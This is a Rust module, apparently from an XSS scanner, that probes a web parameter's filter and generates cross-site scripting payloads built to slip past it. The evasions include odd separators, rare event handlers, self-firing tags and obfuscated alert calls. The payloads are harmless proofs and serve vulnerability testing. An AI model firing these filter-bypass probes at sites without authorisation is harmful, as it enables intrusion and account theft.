//! Makes a payload of parts that a filter lets through one by one.
//!
//! The catalog has each call in a few tags, each tag with a few handlers, and a space in
//! front of nearly all of them. A filter with a rule for each of these refuses all of it,
//! although `<details/open/ontoggle=confirm(1)>` has nothing in it that a rule knows. So
//! once the elements are known that it lets through, one of them is asked for with a
//! harmless handler, written in other ways and by other names. What comes back is sent with
//! every call.

use super::tag_probe::Allowed;
use super::*;
use crate::payload::synthesis::{JS_FUNCS, REFERENCE_CALL};

/// How `{H}`, a handler, may follow the name of a tag. The first is how the catalog has it.
const FORMS: &[&str] = &[
    " {H}=",
    "/{H}=",
    "\n{H}=",
    "\x0c{H}=",
    " {H} =",
    "/{H}\n=",
    " x=''{H}=",
];

/// Handlers of any element. A filter knows the first ones, if it has a list of names.
const NAMES: &[&str] = &[
    "onmouseover",
    "onclick",
    "onpointerenter",
    "onpointerrawupdate",
    "onwheel",
    "onauxclick",
    "onbeforexrselect",
];

/// Calls that the first ones of [`JS_FUNCS`] are not enough for.
const CALLS: &[&str] = &[
    "prompt`1`",
    REFERENCE_CALL,
    "(0,alert)(1)",
    "[2].find(alert)",
];

/// The handler that `tag` calls on its own, and the attribute that it needs for that.
fn own(tag: &str) -> Option<(&'static str, &'static str)> {
    match tag {
        "details" => Some(("ontoggle", "open")),
        "img" | "video" | "audio" => Some(("onerror", "src=x")),
        "svg" | "iframe" => Some(("onload", "")),
        "body" => Some(("onpageshow", "")),
        _ => None,
    }
}

/// A start tag up to the value of its handler.
fn start_of(tag: &str, form: &str, name: &str) -> String {
    let needs = match own(tag) {
        Some((_, needs)) if !needs.is_empty() => format!("{}{needs}", &form[..1]),
        _ => String::new(),
    };
    // Without quotes, a value goes on behind a `/`.
    let needs = needs.replace("/src=x", "/src=''");
    format!("<{tag}{needs}{}", form.replace("{H}", name))
}

/// The starts to ask for: first each part on its own, then what is left.
fn starts(tag: &str) -> [Vec<String>; 2] {
    let own = own(tag).map(|(name, _)| name);
    let names: Vec<&str> = own.into_iter().chain(NAMES.iter().copied()).collect();
    let is_first = |(form, name): &(usize, usize)| *form == 0 || *name == 0;
    let all = (0..FORMS.len()).flat_map(|form| (0..names.len()).map(move |name| (form, name)));
    let (first, rest): (Vec<_>, Vec<_>) = all.partition(is_first);
    // Another way to write it, with two of the rarer names.
    let rest = rest.into_iter().filter(|(_, name)| (3..5).contains(name));
    let write = |(form, name): (usize, usize)| start_of(tag, FORMS[form], names[name]);
    [
        first.into_iter().map(write).collect(),
        rest.map(write).collect(),
    ]
}

/// `start` with every call.
fn payloads(start: &str, allowed: &Allowed) -> Vec<String> {
    let calls = JS_FUNCS.iter().chain(CALLS);
    let closer = &allowed.closer;
    // One that comes back otherwise is found by its class.
    let class = if allowed.is_nested {
        " class={CLASS}"
    } else {
        ""
    };
    let class = crate::scanning::markers::fill_markers(class);
    calls
        .map(|call| {
            format!(
                "{closer}{}",
                allowed.send(&format!("{start}{call}{class}>x"))
            )
        })
        .collect()
}

impl ScanWorkerCtx {
    /// Payloads for an element that the filter of `param` lets through. None if it refuses
    /// every handler.
    pub(super) async fn compose(
        &self,
        param: &Param,
        allowed: Allowed,
        waf_streak: &std::sync::atomic::AtomicU32,
    ) -> Vec<Payload> {
        let allowed = &allowed;
        for starts in starts(allowed.tag) {
            for starts in starts.chunks(self.request_concurrency()) {
                if self.cancelled() {
                    return Vec::new();
                }
                let asked = starts.iter().map(|start| async move {
                    // Without markers: a length limit may leave no room for them.
                    let question = format!("{start}1>");
                    let sent = allowed.send(&question);
                    let page = self.page_for(param, sent, waf_streak).await;
                    page.contains(&question)
                });
                let answers = futures::future::join_all(asked).await;
                if let Some(at) = answers.iter().position(|passes| *passes) {
                    crate::dbg_log!("param {}: {:?} comes through", param.name, starts[at]);
                    let made = payloads(&starts[at], allowed);
                    let made = crate::scanning::xss_common::apply_custom_alert_substitution(
                        made, &self.args,
                    );
                    return made.into_iter().map(Payload::new).collect();
                }
            }
        }
        Vec::new()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_way_to_write_a_handler_runs() {
        use crate::scanning::check_dom_verification::classify_dom_evidence;
        for tag in ["details", "b", "xss", "svg", "img", "iframe", "body"] {
            let allowed = Allowed {
                tag,
                closer: String::new(),
                is_nested: false,
            };
            for start in starts(tag).concat() {
                for payload in payloads(&start, &allowed) {
                    let page = format!("<!doctype html><p>{payload}</p>");
                    // Its attributes go to the `<body>` of the page. There the finder
                    // wants a call by its name.
                    let unnamed = tag == "body" && payload.contains("find(alert)");
                    let runs = classify_dom_evidence(&payload, &page).is_some();
                    assert!(runs || unnamed, "{payload:?}");
                }
            }
        }
    }

    #[test]
    fn the_first_questions_change_one_part_only() {
        let [first, rest] = starts("details");
        assert_eq!(first[0], "<details open ontoggle=");
        assert!(first.contains(&"<details/open/ontoggle=".to_string()));
        assert!(first.contains(&"<details open onclick=".to_string()));
        assert!(!first.contains(&"<details/open/onclick=".to_string()));
        assert!(rest.contains(&"<details/open/onpointerenter=".to_string()));
        assert!(first.len() + rest.len() <= 32);
    }
}
